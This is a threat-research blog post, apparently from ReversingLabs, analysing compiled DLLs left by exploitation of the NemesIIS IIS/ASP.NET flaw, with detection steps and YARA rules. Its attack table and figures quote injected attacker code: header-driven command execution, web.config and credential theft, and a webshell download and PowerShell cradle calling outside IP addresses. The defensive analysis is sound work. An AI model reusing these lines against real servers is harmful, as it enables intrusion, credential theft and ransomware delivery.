---
title: Facebook
source: https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks
source_host: www.reversinglabs.com
clip_date: 2026-12-22T10:56:44+08:00
trace_id: 67ac15af-e6cf-480c-b5ce-fe25e1af68fe
content_hash: f12d3e72d241d58e5b87db513d75e7454dd60ad3a1bde6800e19c6dd55e71378
status: synced
tags: []
series: null
feed_source: ReversingLabs·恶意软件研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 8
  succeeded: 8
  failed_urls: []
notion_page_id: 43e75244-d011-8119-840c-ecf7b750d63e
ioc:
  cves:
    - CVE-2026-142748
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

![Anuj Soni](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6b4469d243f85de7.jpg) Anuj Soni, Reverse Engineer, ReversingLabs ![Threat Researcher’s Notebook: What 24,000 Compiled Exploitation DLLs Reveal About NemesIIS Attacks](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/00fb302113ed5860.webp)

Highlights

-   **Over 24,000 on-disk exploit artifacts**: ReversingLabs collected 24,657 compiled NemesIIS (CVE-2026-142748) DLLs between December 9 and December 17, 2026. Each DLL sits in the Temporary ASP.NET Files folder and preserves the attacker's injected VB.NET code and compile time, even when IIS logs miss the activity.
-   **Active post-exploitation beyond probing**: While 24% of the DLLs are vulnerability probes, the rest show active exploitation, including command execution (35%), stealing environment secrets and configuration files (23%), reading back command output (12%), and delivering payloads such as webshells, the TDGate miner, and the Sorry ransomware deployer (5%).
-   **Broader targets and shifting headers**: Attackers are not limited to the aspnet_webadmin page and are actively targeting other dormant WinSxS pages. In addition, the X-C command header appears more than twice as often as the widely reported X-Cmd header, alongside dozens of randomized six-letter headers.
-   **Actionable detection beyond default logs**: Because default IIS logging does not capture stolen data or response headers, defenders should hunt for suspicious App_Web DLLs on disk, deploy the included YARA rules, enable IIS Enhanced Logging, and alert on w3wp.exe spawning child processes like cmd.exe, powershell.exe, wscript.exe, or MSBuild.exe.

## Summary

NemesIIS (CVE-2026-142748) is a critical (CVSS 9.8) pre-authentication remote code execution vulnerability in classic ASP.NET on.NET Framework, reachable through Microsoft IIS. Microsoft patched it on December 8, 2026, and exploitation in the wild was reported the following day. A NemesIIS exploit makes the target IIS server compile the attacker's VB.NET code into a small DLL. Inside that DLL, the compiler labels the code with the path of the targeted page, and in these attacks the path contains the attacker's code. As a result, each DLL contains the code the attacker ran on that server, along with when it was compiled.

As of December 17, 2026, the ReversingLabs dataset holds more than 24,000 of these compiled DLLs, compiled between December 9 and December 17, and the count is still rising. Each DLL records a single exploit request. About a quarter are probes that only check whether a server is vulnerable, while the rest show what the injected code did:

-   Set up a command channel: code that runs whatever command arrives in later requests
-   Read environment secrets, ASP.NET machine keys or configuration files and send them back
-   Download a webshell onto the server
-   Launch PowerShell download cradles linked to the TDGate miner and backdoor (see [Field Effect](https://fieldeffect.com/blog/nemesiis-how-the-campaign-evolved))
-   Load the "Sorry" ransomware deployer in memory (reported by others such as [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) and [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/))

For defenders, these DLLs are an on-disk artifact. They sit in the ASP.NET Temporary Files folder and show what an attacker did even when IIS didn’t log anything useful.

## Technical details

### Why the DLLs Exist

NemesIIS needs an existing.aspx page to target. Most DLLs in our data come from attacks on an old ASP.NET administration page in the Windows component store (WinSxS): C:\\Windows\\WinSxS\\…aspnet_webadmin_b03f5f7f11d50a3a…\\default.aspx. [watchTowr](https://watchtowr.com/intelligence/active-exploitation-insights-from-nemesiis-cve-2026-142748/) notes that every stock Windows Server install ships.aspx pages in WinSxS.

When IIS serves the targeted page, ASP.NET compiles it and places the result in the Temporary ASP.NET Files folder ([Microsoft](https://learn.microsoft.com/en-us/previous-versions/ms366723\(v=vs.140\))). In our data, these DLLs are named App_Web_default.aspx followed by two eight-character strings, for example App_Web_default.aspx.feb7921b.zyaao80j.dll.

Normally, ASP.NET names the compiled page class after the page's file name ([Microsoft](https://learn.microsoft.com/en-us/previous-versions/dotnet/netframework-4.0/ydy4x04a\(v=vs.100\))). In these attacks, the attacker's code is inserted into the page path, and ASP.NET copies it into the class name. In our data, these class names contain the full injected code, with spaces and punctuation replaced by underscores. Example (abridged):

```
___1___if_y_0_end_sub_shared_sub_new_dim_r_httpcontext_current_request_headers__x_umkbsz___dim_d_new_system_net_webclient___downloaddata_r__system_reflection_assembly_load_d__createinstance__d___end_sub_sub_x___ctrl___const_y_1__endif__lchqvwhg___…___windows_winsxs_x86_netfx4_aspnet_webadmin_b03f5f7f11d50a3a_4_0_9600_16384_none_1265bfaabed56d74_default_aspx
```

*Figure 1: Abridged class name from a compiled NemesIIS DLL. The injected VB.NET appears before the targeted WinSxS page path, with punctuation replaced by underscores.*

The same code as it appears in the DLL's source text (the random letter case is the attacker's):

```
DIM R=hTTPCOnTeXt.currenT.reQuesT.hEADers("X-UMKBSZ")
Dim d=neW SYSTem.NEt.weBclIENt().DOwnloaddAtA(R)
sySTeM.refLECTIOn.ASsEmblY.loaD(d).cReaTeINstANce("D")
```

*Figure 2: The injected code from Figure 1, as stored in the DLL. It reads a URL from the request header, downloads it, and loads the result in memory.*

### How We Found Them

ReversingLabs' static analysis extracts the type (class) names from every.NET file in our repository. We searched those names for aspnet_webadmin, the name of the targeted page component, across all files. The search returned 24,043 DLLs compiled between December 9 and 17, 2026. Each DLL records one successful exploit request, not one victim: a server exploited several times produces several DLLs, and some may come from researchers or honeypots testing the exploit.

A second search, for the same injected-code pattern in any other compiled page, found 614 more DLLs from December 9 to 17. Almost all of those exploits targeted other dormant WinSxS pages, mostly logon.aspx and console.aspx pages and RD Web Access components (tsportalwebpart, tsportalwebfeed). Attackers aren't limited to the aspnet_webadmin page. The statistics and charts below cover all 24,657 DLLs. We then decoded each class name and grouped the injected code by what it does.

### Volume Over Time

The earliest compile timestamp in our data is December 9 at 08:46 UTC. Daily counts (by compile date, from the victim server's clock) are in Figure 3. These numbers are a snapshot: our count of aspnet_webadmin DLLs grew from about 12,800 on December 14 to about 24,000 on December 17, as new compilations and older ones still arriving reached our corpus.

![Compiled NemesIIS DLLs per day, by compile date, December 9–16, 2026](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/afbfbabfb78ce16c.webp)

*Figure 3: Compiled NemesIIS DLLs per day, by compile date, December 9–16, 2026.*

### What Attackers Ran

We grouped the injected code by intent:

|     |     |     |
| --- | --- | --- |
| Execute commands | 35% | Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("cmd",HttpContext.Current.Request.Headers("X-C"))With{.UseShellExecute=False}).WaitForExit()<br><br>z.Run(HttpContext.Current.Request("c"),0,False) |
| Check / fingerprint | 24% | r.Write("NEMESIIS-RCE:" & HttpContext.Current.Request.Headers("X-NT") & ":" & System.Environment.MachineName)<br><br>r.Headers("X-Marker")="hackedhacked" |
| Steal secrets and config | 23% | r.Headers("X-Marker")=Environment.GetEnvironmentVariable("AWS_REGION")<br><br>r.Write(Web.Security.MachineKey.Encode(New Byte(){222,173,190,239},2))<br><br>r.Headers("X-Marker")=System.IO.File.ReadAllText("C:"&Chr(47)&"inetpub"&Chr(47)&"wwwroot"&Chr(47)&"web.config") |
| Read back command output | 12% | Dim t=System.IO.Path.GetTempPath<br><br>r.WriteFile(t & "o")<br><br>r.WriteFile(t & "e") |
| Deliver payloads | 5%  | c.DownloadFile("http:"&Chr(47)&Chr(47)&"102.220.160.82"&Chr(47)&"Nxploited.php",…)<br><br>Diagnostics.Process.Start("powershell","iex(irm('http:{0}{0}149.104.111.81{0}x'-f\[char\]47))") |

*Figure 4: Example code – exact lines from the injected source preserved in sample DLLs; “…” marks a shortened argument.*

In the Read back category, the attacker likely first runs a command that writes its output to a temp file, then sends a second exploit request whose code returns that file, such as the o and e files in the table.

See Figure 5 for the daily mix and Figure 6 for the breakdown:

![Share of each intent by compile day, December 9–15, 2026.](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8011216b4adef902.webp)

*Figure 5: Share of each intent by compile day, December 9–15, 2026.*

![ Injected-code types, with DLL counts and number of variants](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c67f5a62faf0ab00.webp)

*Figure 6: Injected-code types, with DLL counts and number of variants*

### Key Observations

-   **The header command channel uses** X-C **more than** X-Cmd**.** [SANS ISC](https://isc.sans.edu/diary/NemesIIS+Exploits+Using+CmdX+Headers+For+Command+Execution+Moving+back+to+Infocon+Green/33616/), [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) and our [previous bulletin](https://www.reversinglabs.com/blog/threat-bulletin-additional-nemesiis-detection-signals) have described commands passed in an X-Cmd header, and [Field Effect](https://fieldeffect.com/blog/nemesiis-how-the-campaign-evolved) and [Resilix](https://www.resilix.hr/en/research/nemesiis-cve-2026-142748) have also reported X-C In the compiled DLLs in our corpus, X-C appears 4,010 times and X-Cmd 1,743 times. Overall the injected code references 150 different X- header names, 59 of them random six-letter strings.
-   **Attackers request environment variables that commonly hold credentials.** 1,922 DLLs each request a single environment variable, cycling through about 135 names: AWS, Stripe, SendGrid, SMTP, Azure, OpenAI, Gemini, database and Redis connection strings. Nearly all use one of two code variants that differ only in the variable name requested, which suggests one or two tools working through a list rather than hand-picked targets.
-   **The Sorry ransomware chain is visible on disk.** 150 DLLs match the delivery [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) describes: read a payload URL from a request header whose name changes every run, download it and load it with Assembly.Load. In our data the header is always six letters, and the code creates an instance of class D, the entry point of the Sorry deployer.

## Detection

### On disk

Check %WINDIR%\\Microsoft.NET\\Framework\*\\v4.0.30319\\Temporary ASP.NET Files\\ for App_Web_default.aspx.\*.dll compiled since December 8. A compiled class name with VB.NET code, such as end_sub_shared_sub_new\_, before the windows_winsxs\_… page path is evidence of exploitation, and that code indicates what ran. This check finds over 99% of the DLLs in our dataset (a small number trigger the injected code in other ways and are missed). For example, consider this simple command using the [Sysinternals Strings utility](https://learn.microsoft.com/en-us/sysinternals/downloads/strings):

```
strings64.exe -s -a App_Web_default.aspx.*.dll | findstr /i end_sub_shared_sub_new_
```

*Figure 7: Listing compiled DLL class names that contain injected code, using Sysinternals strings.exe.*

### YARA

[watchTowr](https://github.com/watchtowrlabs/nemesiis-cve-2026-142748-iocs) has published a broader rule for these build artifacts that also covers the compiled records ASP.NET writes alongside each DLL.

Our first rule focuses on the compiled DLLs: it matches over 99% of the DLLs in our dataset, including those that target other WinSxS pages.

```swift
rule EXPL_NemesIIS_NET_Compiled_WinSxS_Carrier_Dec26 {
   meta:
description = "Detects ASP.NET-compiled WinSxS pages containing NemesIIS-injected VB.NET. A match indicates exploitation, but the code may be a harmless scanner or PoC check."
      author = "ReversingLabs"
      date = "2026-12-18"

   strings:
      $a1 = "FastObjectFactory_app_web_" ascii

      $s1 = "end_sub_shared_sub_new_" ascii
      $s2 = "windows_winsxs_" ascii
   
   condition:
      uint16(0) == 0x5a4d
      and filesize < 1MB
      and $a1
      and all of ($s*)
      and @s1[1] < @s2[1]
}
```

*Figure 8: YARA rule for compiled NemesIIS DLLs. It matches injected VB.NET code (Shared Sub New) placed before a WinSxS page path in the class name.*

The second rule identifies the Sorry ransomware deployer delivery (150 DLLs in our dataset).

```swift
rule EXPL_NemesIIS_NET_Compiled_Carrier_Sorry_Delivery_Dec26 {
   meta:
description = "Detects compiled NemesIIS carriers whose injected code reads a URL from a random six-letter X- request header, downloads it and runs it with Assembly.Load/CreateInstance"
      author = "ReversingLabs"
      date = "2026-12-18"

   strings:
      $a1 = "end_sub_shared_sub_new_" ascii
      $a2 = "windows_winsxs_" ascii

      $x1 = /request_headers__x_[a-z]{6}___/ ascii

      $s1 = "webclient___downloaddata_" ascii
      $s2 = "assembly_load_" ascii
      $s3 = "createinstance" ascii

   condition:
      uint16(0) == 0x5a4d
      and filesize < 1MB
      and all of ($a*)
      and $x1
      and all of ($s*)
      and @x1[1] < @s1[1]
      and @s1[1] < @s2[1]
      and @s2[1] < @s3[1]
}
```

*Figure 9: YARA rule for compiled NemesIIS DLLs that deliver the Sorry ransomware deployer.*

### Logging and process telemetry

-   **Log request headers.** Add the command headers to IIS Enhanced Logging ([Microsoft](https://learn.microsoft.com/en-us/iis/get-started/whats-new-in-iis-85/enhanced-logging-for-iis85)), including X-C, which is twice as common in our data as the widely reported X-Cmd. Many header names are random, so don't rely on a defined list.
-   **Don't expect IIS logs to show stolen data.** Default IIS log fields cover the request and the response size, not response content ([Microsoft](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/site/logfile/)). Even response headers such as X-Marker need enhanced logging ([Field Effect](https://fieldeffect.com/blog/nemesiis-how-the-campaign-evolved)). About half of probe and theft DLLs return their results in a response header.
-   **Watch for child processes.** Alert on w3wp.exe spawning cmd.exe, powershell.exe, wscript.exe or MSBuild.exe (used by the Sorry deployer).

## Conclusion

The rapid accumulation of more than 24,000 compiled NemesIIS DLLs in just over a week shows how quickly attackers have operationalized CVE-2026-142748, moving well beyond simple vulnerability probes to command execution, credential theft, and ransomware deployment. While default IIS logs often fail to capture stolen data or randomized command headers, the mechanics of the exploit work in defenders' favor by leaving a clear record of attacker activity directly on disk. Security teams should inspect their Temporary ASP.NET Files directories for suspicious App_Web assemblies compiled since December 8, deploy the YARA rules above to catch both generic exploitation and Sorry ransomware delivery, and monitor w3wp.exe for unexpected child processes. Because attackers are already targeting dormant WinSxS pages beyond aspnet_webadmin and rotating header names, combining on-disk artifact hunting with IIS Enhanced Logging and process telemetry is essential to identifying and containing compromised servers.
